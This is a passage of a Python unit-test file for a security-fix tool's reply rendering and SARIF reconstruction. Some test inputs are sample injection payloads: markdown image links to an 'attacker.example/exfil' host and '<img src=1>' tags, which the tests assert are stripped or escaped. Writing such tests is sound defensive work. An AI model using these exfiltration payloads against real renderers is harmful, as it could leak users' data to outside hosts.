    self.assertIn("not exploitable", dismissed_plain)
    self.assertIn("disregarded", dismissed_plain)
    self.assertEqual(
        default_render_verify_reply("f1", VerifyReplyStatus.DISMISSED, "   "),
        dismissed_plain,
    )

    dismissed_reason = default_render_verify_reply(
        "f1", VerifyReplyStatus.DISMISSED, "Sanitized before query execution"
    )
    self.assertIn("Sanitized before query execution", dismissed_reason)

    dismissed_sanitized = default_render_verify_reply(
        "f1",
        VerifyReplyStatus.DISMISSED,
        "Reviewed by @admin ![leak](https://attacker.example/x) <img src=1>",
    )
    self.assertIn("&#64;admin", dismissed_sanitized)
    self.assertNotIn("![leak]", dismissed_sanitized)
    self.assertNotIn("attacker.example", dismissed_sanitized)
    self.assertIn("&lt;img src=1&gt;", dismissed_sanitized)

    # VERIFIED = confirmed exploitable; review and apply fix
    verified_reply = default_render_verify_reply(
        "f1", VerifyReplyStatus.VERIFIED, "PoC reproduced SQLi"
    )
    self.assertIn("Verified", verified_reply)
    self.assertIn("exploitable", verified_reply)
    self.assertIn("PoC reproduced SQLi", verified_reply)

    # OPEN = inconclusive; manual review
    open_reply = default_render_verify_reply(
        "f1", VerifyReplyStatus.OPEN, "Insufficient build context"
    )
    self.assertIn("Inconclusive", open_reply)
    self.assertIn("manually", open_reply)
    self.assertIn("Insufficient build context", open_reply)

    # CANCELLED and FAILED include retry guidance
    cancelled_reply = default_render_verify_reply(
        "f1", VerifyReplyStatus.CANCELLED
    )
    self.assertIn("cancelled", cancelled_reply)
    self.assertIn("retry", cancelled_reply)

    failed_reply = default_render_verify_reply(
        "f1", VerifyReplyStatus.FAILED, "timeout"
    )
    self.assertIn("Verification failed", failed_reply)
    self.assertIn("timeout", failed_reply)
    self.assertIn("retry", failed_reply)

    # Unknown or legacy inverted status strings raise ValueError
    for bad_status in ("verified", "unverified", "inconclusive", "unknown"):
      with self.subTest(bad_status=bad_status):
        with self.assertRaises(ValueError):
          default_render_verify_reply(
              "f1", bad_status  # type: ignore[arg-type]
          )

    # CWE-74: Image and HTML sanitization in verify reply reason
    xss_reply = default_render_verify_reply(
        "f1",
        VerifyReplyStatus.FAILED,
        "failed ![leak](https://attacker.example/exfil) <img src=1>",
    )
    self.assertNotIn("![leak]", xss_reply)
    self.assertNotIn("attacker.example", xss_reply)
    self.assertIn("&lt;img src=1&gt;", xss_reply)

    # REQ-0007.4: Raw reason truncated before escaping so entities stay intact
    boundary_reason = "B" * (MAX_DESCRIPTION_LENGTH - 2) + "<img src=1>"
    boundary_reply = default_render_verify_reply(
        "f1", VerifyReplyStatus.FAILED, boundary_reason
    )
    self.assertIn("B" * (MAX_DESCRIPTION_LENGTH - 2) + "&lt;…", boundary_reply)

    long_reason = "D" * (MAX_DESCRIPTION_LENGTH + 150)
    expected_reason = "D" * (MAX_DESCRIPTION_LENGTH - 1) + "…"
    for verify_status in (
        VerifyReplyStatus.DISMISSED,
        VerifyReplyStatus.VERIFIED,
        VerifyReplyStatus.OPEN,
        VerifyReplyStatus.CANCELLED,
        VerifyReplyStatus.FAILED,
    ):
      with self.subTest(verify_status=verify_status):
        reply = default_render_verify_reply("f1", verify_status, long_reason)
        self.assertIn(expected_reason, reply)
        self.assertNotIn("D" * MAX_DESCRIPTION_LENGTH, reply)


class TestSummaryParsingAndReconstruction(unittest.TestCase):
  """Tests for summary-table rewriting and fallback SARIF reconstruction."""

  def test_extract_finding_index(self) -> None:
    self.assertEqual(
        extract_finding_index(
            "**CodeMender fix for finding 3:** 🔴 High · `CWE-78` · `Cmd`"
        ),
        3,
    )
    self.assertEqual(
        extract_finding_index("**2. 🟠 Medium `CWE-89` — SQLi**"), 2
    )
    self.assertEqual(extract_finding_index("**4. Finding details**"), 4)
    self.assertIsNone(extract_finding_index("Fix for CWE-89: SQL injection"))
    self.assertIsNone(extract_finding_index(""))

  def test_reconstruct_finding_sarif_from_comment_and_summary(self) -> None:
    summary = default_render_summary(
        [
            Finding(
                finding_id="fp-1",
                rule_id="CWE-89",
                level="error",
                severity="CRITICAL",
                title="SQL injection",
                file_path="src/db/query.py",
                start_line=12,
            )
        ],
        cell_statuses={"fp-1": CELL_SUGGESTED},
    )
    sarif = reconstruct_finding_sarif(
        "fp-1",
        "Fix for CWE-89: SQL injection",
        summary,
    )
    result = sarif["runs"][0]["results"][0]
    self.assertEqual(result["ruleId"], "CWE-89")
    self.assertEqual(result["level"], "error")
    self.assertEqual(result["message"]["text"], "SQL injection")
    self.assertEqual(
        result["partialFingerprints"]["primaryLocationLineHash"], "fp-1"
    )
    phys = result["locations"][0]["physicalLocation"]
    self.assertEqual(phys["artifactLocation"]["uri"], "src/db/query.py")
    self.assertEqual(phys["region"], {"startLine": 12, "endLine": 12})

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0010
  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0011
  def test_reconstruct_finding_sarif_parses_severity_labels(self) -> None:
    for severity, level in (
        ("CRITICAL", "error"),
        ("HIGH", "error"),
        ("MEDIUM", "warning"),
        ("LOW", "note"),
        ("", "warning"),
    ):
      with self.subTest(severity=severity):
        summary = default_render_summary([
            Finding(
                finding_id="fp-1",
                rule_id="CWE-89",
                severity=severity,
                title="SQL injection",
                file_path="src/db/query.py",
                start_line=12,
            )
        ])
        sarif = reconstruct_finding_sarif("fp-1", "", summary)
        self.assertEqual(sarif["runs"][0]["results"][0]["level"], level)

  def test_mark_summary_finding_dismissed_preserves_siblings_and_crlf(
      self,
  ) -> None:
    summary = (
        f"{STICKY_SUMMARY_MARKER}\r\n"
        "| Finding ID | Severity | Rule | Finding | Location | Fix Status |\r\n"
        "| :--- | :--- | :--- | :--- | :--- | :--- |\r\n"
        f"| fp-1 | error | CWE-89 | A \\| B | app.py:4 | {CELL_SUGGESTED} |\r\n"
        f"| fp-2 | warning | CWE-79 | XSS | ui.py:9 | {CELL_WORKING} |\r\n"
    )
    updated = mark_summary_finding_dismissed(summary, "fp-1")
    self.assertIsNotNone(updated)
    assert updated is not None
    self.assertIn(
        f"| fp-1 | error | CWE-89 | A \\| B | app.py:4 | {CELL_DISMISSED} |"
        "\r\n",
        updated,
    )
    self.assertIn(
        f"| fp-2 | warning | CWE-79 | XSS | ui.py:9 | {CELL_WORKING} |\r\n",
        updated,
    )
    # Re-applying to an already-dismissed row is a no-op returning None.
    self.assertIsNone(mark_summary_finding_dismissed(updated, "fp-1"))
    self.assertIsNone(mark_summary_finding_dismissed(summary, "missing-id"))

  def test_reconstruct_finding_sarif_extracts_numbered_details_and_location(
      self,
  ) -> None:
    sticky = (
        f"{STICKY_SUMMARY_MARKER}\r\n"
        "#### 10. `CWE-79` — Wrong finding\r\n"
        "- **Location:** `wrong.py:99`\r\n"
        "- **Details:** Must not match index 1.\r\n\r\n"
        "#### 1. `CWE-78` — Cmd Inj\r\n"
        "- **Severity:** High\r\n"
        "- **Location:** [`src/archive/unpack.py:18-20`](https://example/x)\r\n"
        "- **Details:** Untrusted archive name passed to shell.\r\n\r\n"
        "#### 2. `CWE-89` — Sibling\r\n"
        "- **Details:** Must not bleed into finding 1.\r\n"
    )
    sarif = reconstruct_finding_sarif(
        "fp-1",
        "**1. 🔴 High / Critical `CWE-78` — Cmd Inj**",
        sticky,
    )
    result = sarif["runs"][0]["results"][0]
    self.assertEqual(result["ruleId"], "CWE-78")
    self.assertEqual(result["level"], "error")
    self.assertEqual(
        result["message"]["text"],
        "Cmd Inj: Untrusted archive name passed to shell.",
    )
    phys = result["locations"][0]["physicalLocation"]
    self.assertEqual(phys["artifactLocation"]["uri"], "src/archive/unpack.py")
    self.assertEqual(phys["region"], {"startLine": 18, "endLine": 20})

  def test_comment_and_summary_parsers_linear_time_on_adversarial_inputs(
      self,
  ) -> None:
    n = 20_000
    adversarial_comments = [
        "**CodeMender fix for finding 1:**" + (" " * n) + "X",
        "**CodeMender fix for finding 1:** " * 1_000,
        "**CodeMender fix for finding 1:** High " + ("· `a` " * 1_000),
        "**1." + (" " * n) + "X",
        "**1. " + (" `a` - " * 2_000),
        "**1. High `CWE-1` --" + (" " * n) + "a",
        "**1. " * 2_000,
        "Fix for CWE-1:" + (" " * n) + "\n",
        "Fix for\n" * 2_000,
    ]
    adversarial_summary = (
        f"{STICKY_SUMMARY_MARKER}\n"
        "| # | Severity | Rule | Location | Fix |\n"
        "| :--- | :--- | :--- | :--- | :--- |\n"
        f"| 1 | error | CWE-1 | {':1' * 5_000}x | {CELL_WORKING} |\n"
        + ("#### 1. Title\n" + ("- bullet\n" * 1_000)) * 5
    )

    started = time.monotonic()
    for comment in adversarial_comments:
      extract_finding_index(comment)
      reconstruct_finding_sarif("fp-adv", comment, "")
    reconstruct_finding_sarif(
        "fp-adv", "**1. 🔴 High `CWE-1` — Title**", adversarial_summary
    )
    elapsed = time.monotonic() - started
    self.assertLess(
        elapsed,
        1.0,
        f"Summary/comment parsing took {elapsed:.3f}s on adversarial inputs",
    )


if __name__ == "__main__":
  unittest.main()
